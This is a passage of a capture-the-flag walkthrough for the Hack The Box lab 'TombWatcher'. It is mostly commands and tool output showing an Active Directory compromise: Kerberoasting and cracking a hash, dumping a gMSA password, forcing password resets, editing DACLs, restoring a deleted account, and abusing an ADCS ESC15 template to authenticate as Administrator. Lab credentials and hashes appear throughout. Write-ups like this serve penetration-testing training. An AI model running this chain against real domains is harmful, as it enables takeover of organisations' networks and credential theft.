[####################] - 4m     30000/30000   113/s   http://tombwatcher.htb/aspnet_client/system_web/
[####################] - 4m     30000/30000   112/s   http://tombwatcher.htb/ASPNET_CLIENT/
[####################] - 4m     30000/30000   112/s   http://tombwatcher.htb/Aspnet_client/system_web/
[####################] - 4m     30000/30000   113/s   http://tombwatcher.htb/aspnet_Client/system_web/
[####################] - 4m     30000/30000   115/s   http://tombwatcher.htb/ASPNET_CLIENT/system_web/
```

![TombWatcher(/assets/img/posts/tombwatcher/image_1.png)

# Dig

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ dig @10.129.242.158 any tombwatcher.htb

; <<>> DiG 9.20.15-2-Debian <<>> @10.129.242.158 any tombwatcher.htb
; (1 server found)
;; global options: +cmd
;; Got answer:
;; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 25089
;; flags: qr aa rd ra; QUERY: 1, ANSWER: 7, AUTHORITY: 0, ADDITIONAL: 3

;; OPT PSEUDOSECTION:
; EDNS: version: 0, flags:; udp: 4000
;; QUESTION SECTION:
;tombwatcher.htb.               IN      ANY

;; ANSWER SECTION:
tombwatcher.htb.        600     IN      A       10.129.232.167
tombwatcher.htb.        600     IN      A       10.129.242.158
tombwatcher.htb.        3600    IN      NS      dc01.tombwatcher.htb.
tombwatcher.htb.        3600    IN      SOA     dc01.tombwatcher.htb. hostmaster.tombwatcher.htb. 252 900 600 86400 3600
tombwatcher.htb.        600     IN      AAAA    dead:beef::e6cb:5711:2f35:e5db
tombwatcher.htb.        600     IN      AAAA    dead:beef::7b
tombwatcher.htb.        600     IN      AAAA    dead:beef::c81a:235b:fb31:a274

;; ADDITIONAL SECTION:
dc01.tombwatcher.htb.   1200    IN      A       10.129.242.158
dc01.tombwatcher.htb.   1200    IN      AAAA    dead:beef::c81a:235b:fb31:a274

;; Query time: 367 msec
;; SERVER: 10.129.242.158#53(10.129.242.158) (TCP)
;; WHEN: Fri Nov 14 14:01:36 EST 2025
;; MSG SIZE  rcvd: 270
```

# SMB

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ nxc smb tombwatcher.htb -u henry -p 'H3nry_987TGV!'
SMB         10.129.242.158  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:tombwatcher.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.242.158  445    DC01             [+] tombwatcher.htb\henry:H3nry_987TGV!
```

## Shares

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ nxc smb tombwatcher.htb -u henry -p 'H3nry_987TGV!' --shares
SMB         10.129.242.158  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:tombwatcher.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.242.158  445    DC01             [+] tombwatcher.htb\henry:H3nry_987TGV!
SMB         10.129.242.158  445    DC01             [*] Enumerated shares
SMB         10.129.242.158  445    DC01             Share           Permissions     Remark
SMB         10.129.242.158  445    DC01             -----           -----------     ------
SMB         10.129.242.158  445    DC01             ADMIN$                          Remote Admin
SMB         10.129.242.158  445    DC01             C$                              Default share
SMB         10.129.242.158  445    DC01             IPC$            READ            Remote IPC
SMB         10.129.242.158  445    DC01             NETLOGON        READ            Logon server share
SMB         10.129.242.158  445    DC01             SYSVOL          READ            Logon server share
```

## Users

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ nxc smb tombwatcher.htb -u henry -p 'H3nry_987TGV!' --users
SMB         10.129.242.158  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:tombwatcher.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.242.158  445    DC01             [+] tombwatcher.htb\henry:H3nry_987TGV!
SMB         10.129.242.158  445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-
SMB         10.129.242.158  445    DC01             Administrator                 2025-04-25 14:56:03 0       Built-in account for administering the computer/domain
SMB         10.129.242.158  445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain
SMB         10.129.242.158  445    DC01             krbtgt                        2024-11-16 00:02:28 0       Key Distribution Center Service Account
SMB         10.129.242.158  445    DC01             Henry                         2025-05-12 15:17:03 0
SMB         10.129.242.158  445    DC01             Alfred                        2025-05-12 15:17:03 0
SMB         10.129.242.158  445    DC01             sam                           2025-05-12 15:17:03 0
SMB         10.129.242.158  445    DC01             john                          2025-05-19 13:25:10 0
SMB         10.129.242.158  445    DC01             [*] Enumerated 7 local users: TOMBWATCHER
```

# RustHound-CE

```
 rusthound -d tombwatcher.htb -u 'henry' -p 'H3nry_987TGV!' --zip
```

![TombWatcher(/assets/img/posts/tombwatcher/image_2.png)

- WriteSPN Permission over ALFRAD

![TombWatcher(/assets/img/posts/tombwatcher/image_3.png)

- Certificate Service DCOM Access

![TombWatcher(/assets/img/posts/tombwatcher/image_4.png)

## TargetedKerbroast

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ targetedkerberoast -u henry  -p 'H3nry_987TGV!' --dc-host dc01.tombwatcher.htb --dc-ip 10.129.242.158 -d tombwatcher.htb
[*] Starting kerberoast attacks
[*] Fetching usernames from Active Directory with LDAP
[!] Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ faketime "$(ntpdate -q tombwatcher.htb | cut -d ' ' -f 1,2)" targetedkerberoast -u henry  -p 'H3nry_987TGV!' --dc-host dc01.tombwatcher.htb --dc-ip 10.129.242.158 -d tombwatcher.htb

[*] Starting kerberoast attacks
[*] Fetching usernames from Active Directory with LDAP
[+] Printing hash for (Alfred)
$krb5tgs$23$*Alfred$TOMBWATCHER.HTB$tombwatcher.htb/Alfred*$f41f43acedc09fc5ca20c9d0196f871d$fc3885112edffe5d5137812c558383be8d5cc17c41c8748ce2fc62ba6337ef0980c54cae014e78a8a4e8398692a2c27238215ee8e462d53877bf1bc8fe6fe9ae2225b3f46dca873b28e6623f4467e64c83229093b7035211ea90155252617ac7b3bca2350266dcb486af8e71ca54bf1fd84ffe60e2c658ec4441cb7fc61bff14151a9442a54eea3cae3b4f661b4f3ab75e63db46fcffe2f771d5430ff995aedd191e9656fe631f435bee95ac48901fb8b76afbf2e0dba5312354c82d156ca058afa34a51c281959614fc6d72437c325badccb4259caa157dd8c152ade3c72466b16e0f96084b8f3a4abc950a8194c3c58c3b89d9526f54d6a119636656293cc96ad2729fa6489f0f80df1bd7b6967a7fe97a2b63971aeb385b13ef2b2617e002fcb678da5449a655419877756347a84f9000f2797214aa9739690e09de020e482df58156cd48e547ee5a6e662b37f2725d186a8f337d65b368bd1779f79dbaf027125a35886b8d7ada13deebfe0b79772f5031396fcc661eacb55911bb45f1247ba49a3b4a1d261b402b25622363dd3a327031caeea3461bb0f4f53939c3ad4053423101cdea4c33fa5b761a7ab3875df6219fc46bcf10e8af32f7b176d15d9badd288bca883e5c1727d878c94f1365b97f8470178a6a9021a4b8eaac980dad406600faed41230801c0dac77f2955d235dc5f3b4240fed191d83075e2be19b4e278aaf2a95f1b6531265a7769ca9704f21e8c49ee12ab8c8e8c4ae66f8c3e90d41e0c11eabad080a18ebaf115c74176ccd42fc78d6e6fd616b357b73de21bdd74d6d2c239f0d3944293ed00ae1e406d0655ce39db0b3c70b7f923b1b22514198813296c724fe014e12116f57ef9a828b5f873a4c620041357fa660d184f26466b391d295c51b3437f3e7fde01266c9e58bf96ab5c6fd3baa23fc1cc84022f10cb3194f66b639651553064738e79c565be648ee951b4e673d8bb80be0b91ee6f597c5b2a246db7be4899502a38f26b60133b445ce98ffb75193757440b5609525d819cfd3312e410165c5d1c0afbf894e3b7cff7d7ac252b5d0114a2a5d6781b5767779cf33d7117ecf8bd3ddb264ed25c713d255d103c955abd7aa0bc9cc692c2f3ba6a4d76ebc5abe37bee4a203a11812248e1524059bf2086a905bb56ac3d59c0110926739ee66d0b171694d672be25f5ef95ec0e891b049748c01449c931fac4e6a4f3253baa9c5e2f18eb180c203464bc809f785eacbf9ed862a792877cfe384c683d3272f4aec5eae2fb6b49cd50843bfd270c984d30c0e970e530b554f8914484654a9f7a64f2f5febdef9970e85cf19b7b71eb1671bfd6033fab00f7a5928ef59af60108aa8fcf89f13df3c004c85ad5ba0fd87c6ced3285ba0c02391e3e24d5d66944efb05c41587aadd54c22fbdc4407e13b79870baeb48b1a2d7d99a3861d378c80ca6e25a00d826c2ecf595fad37a57
```

## Crack the Hash

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS etype 23 [MD4 HMAC-MD5 RC4])
Will run 6 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
basketball       (?)
1g 0:00:00:00 DONE (2025-11-14 14:44) 50.00g/s 76800p/s 76800c/s 76800C/s 123456..mexico1
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```

- User : Alfred Password : basketball

## BloodyAd — addself

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ bloodyAD --host "10.129.242.158" -d "tombwatcher.htb" -u "alfred" -p "basketball" add groupMember "Infrastructure" "alfred"
[+] alfred added to Infrastructure
```

- Alfred added to infrastructure group

## ReadGMSAPassword

https://www.hackingarticles.in/readgmsapassword-attack/

https://github.com/micahvandeusen/gMSADumpe r

```
python3 gMSADumper.py -u alfred -p basketball -d tombwatcher.htb
```

```
┌──(env)─(kali㉿kali)-[~/tools/gMSADumper]
└─$ python3 gMSADumper.py -u alfred -p basketball -d tombwatcher.htb
Users or groups who can read password for ansible_dev$:
 > Infrastructure
ansible_dev$:::73009e35da7dcea73e835d695e76a836
ansible_dev$:aes256-cts-hmac-sha1-96:aa7df5cfa4812182382e302de4e327aa4ac5a8a1d8b2ef0186f947fff6eec0e8
ansible_dev$:aes128-cts-hmac-sha1-96:887b88f28a0a613ed6c79fd486e11406
```

- Got ansible_dev$

## ForceChangePassword

https://www.hackingarticles.in/forcechangepassword-active-directory-abuse/

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ bloodyAD --host "10.129.242.158" -d "tombwatcher.htb" -u "ansible_dev$" -p :73009e35da7dcea73e835d695e76a836 set password "SAM" "Password123"
[+] Password changed successfully!
```

### Owneredit

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ owneredit.py -action write -new-owner 'sam' -target 'john' -dc-ip 10.129.242.158 'tombwatcher.htb/sam':'Password123'

Impacket v0.14.0.dev0+20251107.4500.2f1d6eb2 - Copyright Fortra, LLC and its affiliated companies

[*] Current owner information below
[*] - SID: S-1-5-21-1392491010-1358638721-2126982587-512
[*] - sAMAccountName: Domain Admins
[*] - distinguishedName: CN=Domain Admins,CN=Users,DC=tombwatcher,DC=htb
[*] OwnerSid modified successfully!
```

### dacledit

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ dacledit.py -action 'write' -rights 'FullControl' -principal 'sam' -target 'john' 'tombwatcher.htb'/'sam':'Password123'
Impacket v0.14.0.dev0+20251107.4500.2f1d6eb2 - Copyright Fortra, LLC and its affiliated companies

[*] DACL backed up to dacledit-20251114-163249.bak
[*] DACL modified successfully!
```

### Password Change GenericALL

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ bloodyAD --host "10.129.242.158" -d "tombwatcher.htb" -u "sam" -p Password123 set password "john" "Password123"
[+] Password changed successfully!
```

## Shell as JOHN

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ nxc winrm tombwatcher.htb -u "john" -p "Password123"
WINRM       10.129.242.158  5985   DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:tombwatcher.htb)
WINRM       10.129.242.158  5985   DC01             [+] tombwatcher.htb\john:Password123 (Pwn3d!)
```

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ evil-winrm-py -i tombwatcher.htb -u 'john' -p 'Password123'
          _ _            _
  _____ _(_| |_____ __ _(_)_ _  _ _ _ __ ___ _ __ _  _
 / -_\ V | | |___\ V  V | | ' \| '_| '  |___| '_ | || |
 \___|\_/|_|_|    \_/\_/|_|_||_|_| |_|_|_|  | .__/\_, |
                                            |_|   |__/  v1.5.0

[*] Connecting to 'tombwatcher.htb:5985' as 'john'
evil-winrm-py PS C:\Users\john\Documents>
```

# RustHound-CE 2

![TombWatcher(/assets/img/posts/tombwatcher/image_5.png)

- John have GenericALL over ADCS

![TombWatcher(/assets/img/posts/tombwatcher/image_6.png)

- Certificate CA-1 shows 8 templates

![TombWatcher(/assets/img/posts/tombwatcher/image_7.png)

- A unknown user have Enroll Right over WEBSERVER Template

- Bloodhound Don’t know it beacuse that user maybe in deleted list

## Certipy

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ certipy-ad find -u 'john' -p 'Password123' -target tombwatcher.htb -dc-ip 10.129.242.158 -stdout
```

- Check all certificates

```
17
    Template Name                       : WebServer
    Display Name                        : Web Server
    Certificate Authorities             : tombwatcher-CA-1
    Enabled                             : True
    Client Authentication               : False
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Extended Key Usage                  : Server Authentication
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 1
    Validity Period                     : 2 years
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2024-11-16T00:57:49+00:00
    Template Last Modified              : 2024-11-16T17:07:26+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
                                          S-1-5-21-1392491010-1358638721-2126982587-1111
      Object Control Permissions
        Owner                           : TOMBWATCHER.HTB\Enterprise Admins
        Full Control Principals         : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Write Owner Principals          : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Write Dacl Principals           : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Write Property Enroll           : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
                                          S-1-5-21-1392491010-1358638721-2126982587-1111
```

- We can see that S-1-5-21-1392491010-1358638721-2126982587-1111 have enroll rights

```
  19
    Template Name                       : Machine
    Display Name                        : Computer
    Certificate Authorities             : tombwatcher-CA-1
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : False
    Certificate Name Flag               : SubjectAltRequireDns
                                          SubjectRequireDnsAsCn
    Enrollment Flag                     : AutoEnrollment
    Extended Key Usage                  : Client Authentication
                                          Server Authentication
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 1
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2024-11-16T00:57:49+00:00
    Template Last Modified              : 2024-11-16T00:57:49+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Domain Computers
                                          TOMBWATCHER.HTB\Enterprise Admins
      Object Control Permissions
        Owner                           : TOMBWATCHER.HTB\Enterprise Admins
        Full Control Principals         : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Write Owner Principals          : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Write Dacl Principals           : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Write Property Enroll           : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Domain Computers
                                          TOMBWATCHER.HTB\Enterprise Admins
    [+] User Enrollable Principals      : TOMBWATCHER.HTB\Domain Computers
    [*] Remarks
      ESC2 Target Template              : Template can be targeted as part of ESC2 exploitation. This is not a vulnerability by itself. See the wiki for more details. Template has schema version 1.
      ESC3 Target Template              : Template can be targeted as part of ESC3 exploitation. This is not a vulnerability by itself. See the wiki for more details. Template has schema version 1.
```

```
  32
    Template Name                       : User
    Display Name                        : User
    Certificate Authorities             : tombwatcher-CA-1
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : False
    Certificate Name Flag               : SubjectAltRequireUpn
                                          SubjectAltRequireEmail
                                          SubjectRequireEmail
                                          SubjectRequireDirectoryPath
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
                                          AutoEnrollment
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Encrypting File System
                                          Secure Email
                                          Client Authentication
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 1
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2024-11-16T00:57:49+00:00
    Template Last Modified              : 2024-11-16T00:57:49+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Domain Users
                                          TOMBWATCHER.HTB\Enterprise Admins
      Object Control Permissions
        Owner                           : TOMBWATCHER.HTB\Enterprise Admins
        Full Control Principals         : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Write Owner Principals          : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Write Dacl Principals           : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Write Property Enroll           : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Domain Users
                                          TOMBWATCHER.HTB\Enterprise Admins
    [+] User Enrollable Principals      : TOMBWATCHER.HTB\Domain Users
    [*] Remarks
      ESC2 Target Template              : Template can be targeted as part of ESC2 exploitation. This is not a vulnerability by itself. See the wiki for more details. Template has schema version 1.
      ESC3 Target Template              : Template can be targeted as part of ESC3 exploitation. This is not a vulnerability by itself. See the wiki for more details. Template has schema version 1.
```

## User 1111 S-1-5-21-1392491010-1358638721-2126982587-1111

### Deleted Users

```
Get-ADObject -Filter 'isDeleted -eq $true -and objectClass -eq "user"' -IncludeDeletedObjects
```

```
evil-winrm-py PS C:\Users\john\Documents> Get-ADObject -Filter 'isDeleted -eq $true -and objectClass -eq "user"' -IncludeDeletedObjects

Deleted           : True
DistinguishedName : CN=cert_admin\0ADEL:f80369c8-96a2-4a7f-a56c-9c15edd7d1e3,CN=Deleted Objects,DC=tombwatcher,DC=htb
Name              : cert_admin
                    DEL:f80369c8-96a2-4a7f-a56c-9c15edd7d1e3
ObjectClass       : user
ObjectGUID        : f80369c8-96a2-4a7f-a56c-9c15edd7d1e3

Deleted           : True
DistinguishedName : CN=cert_admin\0ADEL:c1f1f0fe-df9c-494c-bf05-0679e181b358,CN=Deleted Objects,DC=tombwatcher,DC=htb
Name              : cert_admin
                    DEL:c1f1f0fe-df9c-494c-bf05-0679e181b358
ObjectClass       : user
ObjectGUID        : c1f1f0fe-df9c-494c-bf05-0679e181b358

Deleted           : True
DistinguishedName : CN=cert_admin\0ADEL:938182c3-bf0b-410a-9aaa-45c8e1a02ebf,CN=Deleted Objects,DC=tombwatcher,DC=htb
Name              : cert_admin
                    DEL:938182c3-bf0b-410a-9aaa-45c8e1a02ebf
ObjectClass       : user
ObjectGUID        : 938182c3-bf0b-410a-9aaa-45c8e1a02ebf
```

```
 Get-ADObject -filter 'isDeleted -eq $true -and name -ne "Deleted Objects"' -includeDeletedObjects -property objectSid,lastKnownParent
```

- Show deleted users with Sid and LastParent

```
evil-winrm-py PS C:\Users\john\Documents> Get-ADObject -filter 'isDeleted -eq $true -and name -ne "Deleted Objects"' -includeDeletedObjects -property objectSid,lastKnownParent

Deleted           : True
DistinguishedName : CN=cert_admin\0ADEL:f80369c8-96a2-4a7f-a56c-9c15edd7d1e3,CN=Deleted Objects,DC=tombwatcher,DC=htb
LastKnownParent   : OU=ADCS,DC=tombwatcher,DC=htb
Name              : cert_admin
                    DEL:f80369c8-96a2-4a7f-a56c-9c15edd7d1e3
ObjectClass       : user
ObjectGUID        : f80369c8-96a2-4a7f-a56c-9c15edd7d1e3
objectSid         : S-1-5-21-1392491010-1358638721-2126982587-1109

Deleted           : True
DistinguishedName : CN=cert_admin\0ADEL:c1f1f0fe-df9c-494c-bf05-0679e181b358,CN=Deleted Objects,DC=tombwatcher,DC=htb
LastKnownParent   : OU=ADCS,DC=tombwatcher,DC=htb
Name              : cert_admin
                    DEL:c1f1f0fe-df9c-494c-bf05-0679e181b358
ObjectClass       : user
ObjectGUID        : c1f1f0fe-df9c-494c-bf05-0679e181b358
objectSid         : S-1-5-21-1392491010-1358638721-2126982587-1110

Deleted           : True
DistinguishedName : CN=cert_admin\0ADEL:938182c3-bf0b-410a-9aaa-45c8e1a02ebf,CN=Deleted Objects,DC=tombwatcher,DC=htb
LastKnownParent   : OU=ADCS,DC=tombwatcher,DC=htb
Name              : cert_admin
                    DEL:938182c3-bf0b-410a-9aaa-45c8e1a02ebf
ObjectClass       : user
ObjectGUID        : 938182c3-bf0b-410a-9aaa-45c8e1a02ebf
objectSid         : S-1-5-21-1392491010-1358638721-2126982587-1111
```

- Cert_admin is a deleted user

- It shows as 3 time with 3 sid’s We sid 1111 as last part

### Restore Deleted User

- We have GenericALL over ADCS and Cert_admin is a Child Over ADCS and We have higher parent over it

```
Restore-ADObject -Identity "938182c3-bf0b-410a-9aaa-45c8e1a02ebf"
```

- Use Gid to Restore the User

### ChangePassword Of cert_admin

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ bloodyAD --host "10.129.242.158" -d "tombwatcher.htb" -u "john" -p Password123 set password "cert_admin" "Password123"
[+] Password changed successfully!
```

### Certipy-ad

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ certipy-ad find -u 'cert_admin' -p 'Password123' -target tombwatcher.htb -dc-ip 10.129.242.158 -vulnerable -stdout
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 13 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'tombwatcher-CA-1' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'tombwatcher-CA-1'
[*] Checking web enrollment for CA 'tombwatcher-CA-1' @ 'DC01.tombwatcher.htb'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : tombwatcher-CA-1
    DNS Name                            : DC01.tombwatcher.htb
    Certificate Subject                 : CN=tombwatcher-CA-1, DC=tombwatcher, DC=htb
    Certificate Serial Number           : 3428A7FC52C310B2460F8440AA8327AC
    Certificate Validity Start          : 2024-11-16 00:47:48+00:00
    Certificate Validity End            : 2123-11-16 00:57:48+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : TOMBWATCHER.HTB\Administrators
      Access Rights
        ManageCa                        : TOMBWATCHER.HTB\Administrators
                                          TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        ManageCertificates              : TOMBWATCHER.HTB\Administrators
                                          TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Enroll                          : TOMBWATCHER.HTB\Authenticated Users
Certificate Templates
  0
    Template Name                       : WebServer
    Display Name                        : Web Server
    Certificate Authorities             : tombwatcher-CA-1
    Enabled                             : True
    Client Authentication               : False
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Extended Key Usage                  : Server Authentication
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 1
    Validity Period                     : 2 years
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2024-11-16T00:57:49+00:00
    Template Last Modified              : 2024-11-16T17:07:26+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
                                          TOMBWATCHER.HTB\cert_admin
      Object Control Permissions
        Owner                           : TOMBWATCHER.HTB\Enterprise Admins
        Full Control Principals         : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Write Owner Principals          : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Write Dacl Principals           : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Write Property Enroll           : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
                                          TOMBWATCHER.HTB\cert_admin
    [+] User Enrollable Principals      : TOMBWATCHER.HTB\cert_admin
    [!] Vulnerabilities
      ESC15                             : Enrollee supplies subject and schema version is 1.
    [*] Remarks
      ESC15                             : Only applicable if the environment has not been patched. See CVE-2024-49019 or the wiki for more details.
```

- It shows webserver is vulnerble to ESC15

# ESC15

https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ certipy-ad req \
    -u 'cert_admin' -p 'Password123' \
    -dc-ip '10.129.242.158' -target 'dc01.tombwatcher.htb' \
    -ca 'tombwatcher-CA-1' -template 'WebServer' \
    -upn 'administrator@tombwatcher.htb' -sid 'S-1-5-21-1392491010-1358638721-2126982587-500' \
    -application-policies 'Client Authentication'
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 5
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@tombwatcher.htb'
[*] Certificate object SID is 'S-1-5-21-1392491010-1358638721-2126982587-500'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

```
┌──(kali㉿kali)-[~/htb/tombwatcher]
└─$ certipy-ad auth -pfx 'administrator.pfx' -dc-ip '10.129.242.158' -ldap-shell
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@tombwatcher.htb'
[*]     SAN URL SID: 'S-1-5-21-1392491010-1358638721-2126982587-500'
[*]     Security Extension SID: 'S-1-5-21-1392491010-1358638721-2126982587-500'
[*] Connecting to 'ldaps://10.129.242.158:636'
[*] Authenticated to '10.129.242.158' as: 'u:TOMBWATCHER\\Administrator'
Type help for list of commands

#
```

- In the LDAP shell we can add john to Administrators group

```
# add_user_to_group john Administrators
Adding user: john to group Administrators result: OK
```

```
evil-winrm-py PS C:\Users\john\Documents> whoami /all

USER INFORMATION
----------------

User Name        SID
================ ==============================================
tombwatcher\john S-1-5-21-1392491010-1358638721-2126982587-1106

GROUP INFORMATION
-----------------

Group Name                                 Type             SID          Attributes
========================================== ================ ============ ===============================================================
Everyone                                   Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators                     Alias            S-1-5-32-544 Mandatory group, Enabled by default, Enabled group, Group owner
BUILTIN\Remote Management Users            Alias            S-1-5-32-580 Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
BUILTIN\Certificate Service DCOM Access    Alias            S-1-5-32-574 Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access Alias            S-1-5-32-554 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                       Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication           Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level       Label            S-1-16-12288

PRIVILEGES INFORMATION
----------------------

Privilege Name                            Description                                                        State
========================================= ================================================================== =======
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Enabled
SeMachineAccountPrivilege                 Add workstations to domain                                         Enabled
SeSecurityPrivilege                       Manage auditing and security log                                   Enabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Enabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Enabled
SeSystemProfilePrivilege                  Profile system performance                                         Enabled
SeSystemtimePrivilege                     Change the system time                                             Enabled
SeProfileSingleProcessPrivilege           Profile single process                                             Enabled
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Enabled
SeCreatePagefilePrivilege                 Create a pagefile                                                  Enabled
SeBackupPrivilege                         Back up files and directories                                      Enabled
SeRestorePrivilege                        Restore files and directories                                      Enabled
SeShutdownPrivilege                       Shut down the system                                               Enabled
SeDebugPrivilege                          Debug programs                                                     Enabled
SeSystemEnvironmentPrivilege              Modify firmware environment values                                 Enabled
SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled
